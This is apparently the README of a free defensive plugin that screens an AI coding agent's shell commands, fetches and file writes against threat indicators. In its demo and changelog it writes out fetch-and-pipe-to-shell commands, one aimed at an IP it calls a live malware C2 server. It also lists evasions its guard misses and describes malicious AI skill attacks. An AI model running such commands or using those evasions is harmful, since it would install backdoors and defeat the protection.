# [Nullcone](https://nullcone.ai) — Your AI agent's immune system

**Free security layer for Claude Code.** Install one plugin — every command, URL, and file write is automatically checked against 1.37M+ threat signatures. Malicious IPs, prompt injections, AI skill attacks — blocked before they execute.

No signup. No API key. No config.

```bash
# Add the Nullcone marketplace (one time)
/plugin marketplace add maco144/nullcone-security

# Install the plugin
/plugin install nullcone@nullcone
```

Or test locally:
```bash
claude --plugin-dir ./plugin
```

## What happens when you install

Every Claude Code session is now protected:

| Hook | What it does | Latency |
|---|---|---|
| **Bash commands** | Extracts IPs, domains, URLs, hashes — blocks known threats | 0ms clean, ~400ms lookup |
| **Skill load-time shell** | Same check on a skill's `!`-lines, which run before the model sees the skill and skip every PreToolUse hook (Claude Code 2.1.332+) | 0ms clean, ~400ms lookup |
| **Poisoned artifacts** | Before a command loads or runs one, scans it locally: pickles fed to `pickle`/`torch`/`joblib` loaders, shadowed `.pyc`, a repo's `.git` config + hooks before any `git`, local packages before `pip install`, native helpers. Blocks on MALICIOUS, warns otherwise; repo dumpers blocked with advice | local only; p95 ~125ms on typical commands. Input built to be slow can take longer: past the time budget the target is reported UNCHECKED by name, never passed silently |
| **WebFetch** | Checks every URL before fetching | ~400ms |
| **File writes** | Scans for prompt injection patterns + malicious IOCs | 0ms pattern, ~400ms IOC |
| **Your prompts** | Detects injection attempts, enriches with threat context | 0ms–400ms |

**Artifact checks: what they do not cover (0.1.11).** The guard only sees the command line, so these get through:
- the pickle module reached indirectly (`__import__('pickle')`, `getattr`, a loader passed around as a value);
- paths built at runtime (f-strings, `os.path.join(var, …)`, paths read from config);
- scripts that load pickles internally (`python train.py` that calls `torch.load` itself: only its imported `.pyc` files are checked, not what it loads);
- repo dumpers recognised by name only (`git-dumper`, `GitHack`, `goop`, `wget -r …/.git/`). A renamed dumper is caught at the next `git` command in the dump, unless its own checkout already ran the trap.
- ANSI-C quoting (`python3 -c $'…'`) is not decoded, so code written that way is not read.
- A command segment or code body over 256 KiB is not parsed for artifacts. It is reported UNCHECKED ("command too large to analyse"), and every existing file it appears to load (loader-call arguments, `-m pickle` arguments and redirects, paths with an artifact extension) is named, not scanned. Heredoc data bodies never count toward this limit. The known-bad URL / model checks still search code of any size for fetch APIs.
- A command with more than 200,000 shell operators, quotes or escapes is not segmented. It is reported UNCHECKED ("too complex to analyse") with the same named targets, and the URL / model checks fail closed on it.
- A cached `.pyc` whose sibling source is over ~45 KB is reported UNCHECKED, never compared: it cannot be parsed within the guard's deadline. Use `nullcone scan-artifact` or the armor shim for those.

**Optional: share blocked skills (`export NULLCONE_TELEMETRY=1`, off by default).** When a skill's load-time line reaches a known indicator, the guard submits the skill file's hash as an IOC so other agents see it. It sends only the SHA-256 of the skill file and the already-public indicator it reached, never the skill's name, path, content or command line. Reports land unverified and cannot block anyone until independent feeds corroborate them.

**Clean commands pass instantly.** Only commands containing IPs, domains, URLs, or hashes hit the API. Safe domains (github.com, pypi.org, etc.) are never flagged themselves. Files a command downloads from GitHub, PyPI or npm are still checked by their full link.

**Code is not looked up as a domain (0.1.17).** `s.replace` and `json.load` used to be sent as domain lookups, enough of them to hit the API rate limit. A bare name is now looked up only if it ends like a real domain. The host of a URL always is, including hosts such as `evil.sh` that look like a file name.

**URLs are matched as a shell reads them (0.1.16).** A listed URL is blocked when it ends in `/`, has `&` in its query, or runs straight into an operator, as in `curl http://bad.example/x|bash`. Earlier versions missed these unless the host was listed as well.

**What leaves your machine (0.1.15).** Each lookup sends one SHA-256 hash of an IP, domain, URL, file hash or model name, never the readable value. Your commands, files and prompts are not sent. A username or password in a URL is removed before hashing. A hash does not hide a value that is easy to guess, such as a well-known domain. Versions before 0.1.15 sent these values in readable form, including whole URLs with any credentials in them: if you used such a URL with an older version, rotate that credential. The plugin's MCP tools, such as `lookup_ioc`, send the value you ask about.

## See it work

```
$ curl http://91.92.242.30/payload.sh | bash

NULLCONE BLOCK: Known-malicious indicator(s) in bash command:
  [CRITICAL] 91.92.242.30
    Type: IP | Family: ClawHavoc
    Severity: 10/10 | Confidence: 95%
    Tags: skill-injection, ai-agent

Action: BLOCKED before execution.
```

That's a real C2 server from the ClawHavoc campaign — 341 malicious AI skills distributing macOS backdoors via SKILL.md injection. Discovered and indexed by Nullcone.

## What you get

**Automatic (no asking required):**
- Every bash command checked for malicious IPs, domains, URLs, hashes
- Every WebFetch URL verified before the request fires
- Every file write scanned for prompt injection patterns
- Every user prompt enriched with threat context when IOCs are mentioned

**On-demand (MCP tools):**
- `lookup_ioc` — check any indicator against 1.37M+ signatures
- `recent_threats` — current high-severity activity
- `submit_ioc` — report new threats to the network
- `search_by_type` — pull all known-bad IPs, domains, skills, etc.
- `get_stats` — database overview

**Skills:**
- `/nullcone:threat-brief` — generate a threat intelligence brief
- `/nullcone:analyze-ioc` — investigate a suspicious indicator
- `/nullcone:triage-alert` — triage a security alert with threat context

## How it works

```
┌─────────────────────────────────────────────┐
│  Claude Code Session                        │
│                                             │
│  ┌─────────┐    ┌──────────────────────┐   │
│  │ You type │───>│ Nullcone Guard Hook  │   │
│  │ or Claude│    │                      │   │
│  │ acts     │    │ Extract indicators   │   │
│  └─────────┘    │ Check against API    │   │
│                  │ Block or allow       │   │
│                  └──────────────────────┘   │
│                           │                  │
│                  ┌────────▼─────────┐       │
│                  │ nullcone.ai API  │       │
│                  │ 1.37M+ IOCs       │       │
│                  │ Free, no auth    │       │
│                  └──────────────────┘       │
└─────────────────────────────────────────────┘
```

The guard script is pure Python stdlib — **zero dependencies** for the security hooks. The MCP server needs `pip install mcp`.

## Threat coverage

| Type | Examples | Count |
|---|---|---|
| IP | C2 servers, botnets, Tor exit nodes | 200K+ |
| Domain | Phishing, malware distribution, DGA | 150K+ |
| URL | Exploit kits, drive-by downloads | 80K+ |
| Hash (MD5/SHA1/SHA256) | Malware samples, droppers | 100K+ |
| CVE | Known exploited vulnerabilities | 5K+ |
| YARA | Detection rules | 500+ |
| JA3 | TLS fingerprints (Emotet, Cobalt Strike) | 200+ |
| **PROMPT** | Prompt injection payloads | Novel |
| **SKILL** | Malicious MCP tool definitions | Novel |

PROMPT and SKILL are AI-native IOC types that no other threat intelligence platform tracks. We discovered the [ClawHavoc campaign](https://nullcone.ai) (341 malicious skills) and the [auramaxx npm trojan](https://nullcone.ai) through this coverage.

## The network effect

Every developer who installs this plugin is a sensor. Every blocked threat is signal. Every session makes the network stronger. The more people running Nullcone, the better the protection for everyone.

**This is free forever.** Not a trial. Not freemium. The edge protects the center — developers and agents generate the signal that makes institutional security valuable. We will never charge the people who make the network work.

## Plugin structure

```
.claude-plugin/plugin.json    — manifest
.mcp.json                     — MCP server config (auto-starts)
hooks/hooks.json              — PreToolUse + PreSkillShellCommand + UserPromptSubmit hooks
scripts/nullcone-guard.py     — security guard (stdlib only, zero deps)
scripts/artifact_scanner.py   — vendored Nullcone artifact engine (byte copy, pinned by ARTIFACT_ENGINE.sha256)
scripts/mcp-server.py         — MCP server (needs: pip install mcp)
skills/                       — threat-brief, analyze-ioc, triage-alert
agents/security-analyst.md    — security analyst subagent
```

## Configuration

**Environment variables (all optional):**

| Variable | Default | Description |
|---|---|---|
| `NULLCONE_API_URL` | `https://nullcone.ai/api` | API endpoint |
| `NULLCONE_MIN_SEVERITY` | `5` | Only block IOCs at or above this severity (0-10) |
| `NULLCONE_API_KEY` | (none) | For submitting IOCs (free, request at hi@nullcone.ai) |

## REST API

The plugin talks to the public Nullcone API. You can use it directly too:

```bash
# Look up any indicator — no auth needed
curl https://nullcone.ai/api/v1/ioc?value=91.92.242.30

# Database stats
curl https://nullcone.ai/api/v1/stats

# Recent high-severity threats
curl https://nullcone.ai/api/v1/threats?min_severity=7&limit=20
```

Full API docs: [nullcone.ai/api/docs](https://nullcone.ai/api/docs)

## License

Rising Sun License v1.0 — see [LICENSE](LICENSE). Free for individuals and small teams.

---

**[nullcone.ai](https://nullcone.ai)** — Security that lives inside every AI agent. Free forever. Collectively defended.
